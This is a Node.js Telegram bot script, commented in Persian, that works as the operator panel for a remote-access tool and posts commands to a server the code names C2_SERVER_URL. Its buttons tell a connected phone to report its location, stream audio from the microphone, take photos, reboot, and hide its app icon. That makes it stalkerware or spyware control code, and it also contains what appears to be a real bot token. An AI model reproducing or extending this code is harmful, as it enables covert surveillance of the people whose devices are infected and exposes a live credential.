const TelegramBot = require('node-telegram-bot-api');
const axios = require('axios');

const token = '8100137501:AAEO2ndPunQuF4whC85dqcl6R_ZgtcnMAuI'; // <-- توکن ربات خود را اینجا قرار دهید
const C2_SERVER_URL = 'https://your-production-railway-url.up.railway.app'; // <-- آدرس سرور را اینجا قرار دهید
const bot = new TelegramBot(token, { polling: true });
let devices = {};

const mainMenu = { reply_markup: { inline_keyboard: [[{ text: '📍 لوکیشن', callback_data: 'get_location' }], [{ text: '🎤 ضبط صدا', callback_data: 'start_audio_stream' }], [{ text: '📷 عکس', callback_data: 'take_picture' }], [{ text: '⚙️ سیستم', callback_data: 'system_menu' }]] }};
const systemMenu = { reply_markup: { inline_keyboard: [[{ text: '💡 تنظیم روشنایی', callback_data: 'prompt_set_brightness' }], [{ text: '🔊 تنظیم صدا', callback_data: 'prompt_set_volume' }], [{ text: '🔄 ری‌استارت', callback_data: 'reboot_device' }], [{ text: '👁️ مخفی کردن آیکون', callback_data: 'hide_icon' }], [{ text: '⬅️ بازگشت', callback_data: 'menu_main' }]] }};

bot.onText(/\/start/, (msg) => bot.sendMessage(msg.chat.id, "پنل مدیریتی گاردian فعال است.", mainMenu));
bot.on('callback_query', (query) => {
    const chatId = query.message.chat.id; const action = query.data;
    if (action.startsWith('menu_')) {
        switch (action) {
            case 'menu_main': bot.editMessageText("منوی اصلی:", { chat_id: chatId, message_id: query.message.message_id, reply_markup: mainMenu.reply_markup }); break;
            case 'system_menu': bot.editMessageText("منوی سیستم:", { chat_id: chatId, message_id: query.message.message_id, reply_markup: systemMenu.reply_markup }); break;
        }
        bot.answerCallbackQuery(query.id); return;
    }
    const deviceId = Object.keys(devices)[0];
    if (deviceId) {
        axios.post(`${C2_SERVER_URL}/command/${deviceId}`, { action: action }).then(() => bot.answerCallbackQuery(query.id, `دستور '${action}' ارسال شد.`)).catch(err => bot.answerCallbackQuery(query.id, "خطا!"));
    } else { bot.answerCallbackQuery(query.id, "هیچ دستگاهی متصل نیست!"); }
});

console.log("ربات تلگرام فعال است...");